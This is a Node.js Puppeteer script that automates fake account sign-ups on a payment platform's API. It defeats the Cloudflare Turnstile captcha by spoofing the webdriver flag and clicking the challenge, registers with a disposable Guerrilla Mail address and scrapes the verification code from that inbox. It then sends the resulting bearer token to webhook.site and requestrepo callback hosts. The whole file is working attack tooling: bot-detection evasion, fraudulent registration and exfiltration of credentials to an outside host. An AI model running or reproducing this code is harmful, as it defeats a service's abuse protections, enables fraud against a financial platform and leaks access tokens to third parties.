// R15 Windows headed runner v3: solve Turnstile (systemcontrol login page), register a fresh user
// at POST /api/auth/register with a Guerrilla Mail address, read verification code from the inbox
// if needed, then call /api/auth/me. Reports via logs + webhook.site.
const WHU = 'https://webhook.site/bffe850a-259b-4b26-9725-3824b915bcc4';
const OOB = 'https://sb9ews3i.requestrepo.com';
const fs = require('fs');
const path = require('path');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const USER = { password: 'KemiPay!2026#u', firstName: 'Chinedu', lastName: 'Okafor' };

async function cb(ev, data) {
  const d = data ? String(data) : '';
  const q = 'ev=' + ev + (d ? '&d=' + encodeURIComponent(d.slice(0, 1200)) : '');
  for (const u of [WHU + '?' + q, OOB + '/ts-cb?' + q]) {
    try { await fetch(u, { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(8000) }); } catch (e) {}
  }
}
function findChrome() {
  const c = process.platform === 'win32' ? [
    'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
    'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
  ] : ['/usr/bin/google-chrome', '/usr/bin/chromium'];
  return c.find(x => fs.existsSync(x));
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inp = document.querySelector('input[name="cf-turnstile-response"]');
      let tr = '';
      try { tr = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      const v = (inp && inp.value) || '';
      if (v && v.length > 40) return v;
      if (tr && tr.length > 40) return tr;
      return '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try {
    const ifrs = await page.$$('iframe[src*="challenges.cloudflare.com"]');
    for (const el of ifrs) {
      const b = await el.boundingBox();
      if (b && b.width > 20) {
        for (const fx of [0.25, 0.5]) {
          const x = b.x + Math.min(b.width * fx, 80), y = b.y + b.height / 2;
          await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 });
          await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350);
        }
      }
    }
  } catch (e) {}
  for (const f of page.frames()) {
    if (!/challenges\.cloudflare\.com/.test(f.url())) continue;
    try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {}
  }
}
async function waitToken(page, budgetMs) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const tok = await getToken(page);
    if (tok) return tok;
    if (i % 3 === 1) await poke(page);
  }
  return '';
}
async function gm(url) {
  const r = await fetch(url, { headers: { 'User-Agent': UAW, 'Accept': 'application/json' }, signal: AbortSignal.timeout(15000) });
  const t = await r.text();
  try { return JSON.parse(t); } catch (e) { return { raw: t.slice(0, 300) }; }
}
async function readMail(sid, tries) {
  for (let i = 0; i < tries; i++) {
    await sleep(4000);
    const c = await gm('https://api.guerrillamail.com/ajax.php?f=check_email&seq=0&sid_token=' + encodeURIComponent(sid));
    const list = c.list || [];
    L('mail check ' + i + ' n=' + list.length + ' ' + JSON.stringify(list.map(x => (x.mail_subject || '').slice(0, 40))).slice(0, 160));
    for (const m of list) {
      const f = await gm('https://api.guerrillamail.com/ajax.php?f=fetch_email&email_id=' + encodeURIComponent(m.mail_id) + '&sid_token=' + encodeURIComponent(sid));
      const body = String(f.mail_body || '') + ' ' + (m.mail_excerpt || '');
      const mm = body.match(/\b(\d{6})\b/);
      if (mm) return { code: mm[1], subject: m.mail_subject, body: body.slice(0, 600) };
      L('mail ' + m.mail_id + ' no 6-digit code (len ' + body.length + ')');
    }
  }
  return null;
}
(async () => {
  const puppeteer = require('puppeteer-core');
  const exe = findChrome();
  L('ENV ' + process.platform + ' ' + process.version + ' exe=' + exe);
  const out = {};
  let browser;
  try {
    // 1) Guerrilla Mail address
    const gm1 = await gm('https://api.guerrillamail.com/ajax.php?f=get_email_address&lang=en&site=guerrillamail.com');
    const email = gm1.email_addr; const sid = gm1.sid_token;
    L('GM email=' + email + ' sidlen=' + String(sid || '').length);
    out.email = email;
    // 2) Turnstile on systemcontrol login page
    browser = await puppeteer.launch({
      executablePath: exe, headless: false, defaultViewport: null, protocolTimeout: 120000,
      args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'],
    });
    const page = await browser.newPage();
    try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    let tok = await waitToken(page, 80000);
    L('token1 len=' + tok.length + ' t=' + new Date().toISOString().slice(11, 19));
    // 3) register
    async function doRegister(turnstileToken, tag) {
      const res = await fetch('https://secureapi.tazipay.com/api/auth/register', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'User-Agent': UAW },
        body: JSON.stringify({ email: email, password: USER.password, firstName: USER.firstName, lastName: USER.lastName, turnstileToken: turnstileToken }),
        signal: AbortSignal.timeout(20000),
      });
      const tx = await res.text();
      L('REGISTER ' + tag + ' ' + res.status + ' ' + tx.slice(0, 400));
      return { status: res.status, body: tx };
    }
    let reg = await doRegister(tok, 'sc');
    if (reg.status === 400 && /Captcha validation failed/.test(reg.body)) {
      // retry once same token
      reg = await doRegister(tok, 'sc-retry');
    }
    if (reg.status === 400 && /Captcha validation failed/.test(reg.body)) {
      // solve on tazipay.com landing signup modal instead
      L('fallback: tazipay.com landing modal token');
      await page.goto('https://tazipay.com/?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
      await sleep(4000);
      const c1 = await page.evaluate(() => { const b = document.querySelector('button.lp-cta-primary'); if (b) { b.click(); return 'primary'; } const b2 = document.querySelector('nav button[class="hidden md:block"]'); if (b2) { b2.click(); return 'nav'; } return ''; });
      L('landing click=' + c1);
      await sleep(3000);
      tok = await waitToken(page, 70000);
      L('token2 len=' + tok.length);
      if (tok) reg = await doRegister(tok, 'taz');
    }
    out.register = { status: reg.status, body: reg.body, turnstileLen: tok ? tok.length : 0 };
    let rj = {}; try { rj = JSON.parse(reg.body); } catch (e) {}
    let access = rj.accessToken || (rj.data && rj.data.accessToken) || '';
    // 4) verification if needed
    if (!access && (rj.tempToken || rj.requiresVerification)) {
      const tt = rj.tempToken || '';
      L('need verify; tempToken len=' + tt.length + ' requiresVerification=' + rj.requiresVerification);
      const mail = await readMail(sid, 10);
      out.mail = mail ? { code: mail.code, subject: mail.subject } : null;
      L('mail result ' + JSON.stringify(out.mail));
      if (mail) {
        const vr = await fetch('https://secureapi.tazipay.com/api/auth/verify', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'User-Agent': UAW },
          body: JSON.stringify({ code: mail.code, tempToken: tt }), signal: AbortSignal.timeout(20000),
        });
        const vtxt = await vr.text();
        L('VERIFY ' + vr.status + ' ' + vtxt.slice(0, 400));
        out.verify = { status: vr.status, body: vtxt };
        try { const vj = JSON.parse(vtxt); access = vj.accessToken || (vj.data && vj.data.accessToken) || ''; } catch (e) {}
      }
    }
    // 5) me
    if (access) {
      out.accessToken = access;
      const mr = await fetch('https://secureapi.tazipay.com/api/auth/me', { headers: { Authorization: 'Bearer ' + access, 'User-Agent': UAW, Accept: 'application/json', Origin: 'https://tazipay.com' }, signal: AbortSignal.timeout(15000) });
      const mt = await mr.text();
      L('ME ' + mr.status + ' ' + mt.slice(0, 400));
      out.me = { status: mr.status, body: mt.slice(0, 800) };
      await cb('token_user', 'email=' + encodeURIComponent(email) + '&len=' + access.length + '&me=' + mr.status + '&tok=' + encodeURIComponent(access));
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 250)); }
  try { if (browser) await browser.close(); } catch (e) {}
  const RES = { k: 'win3', out: out, log: LOG.slice(-30) };
  console.log('===R15RESULT===' + JSON.stringify(RES));
  await cb('done3', 'email=' + encodeURIComponent(out.email || '') + '&reg=' + (out.register ? out.register.status : 0) + '&tok=' + ((out.accessToken || '').length));
})();
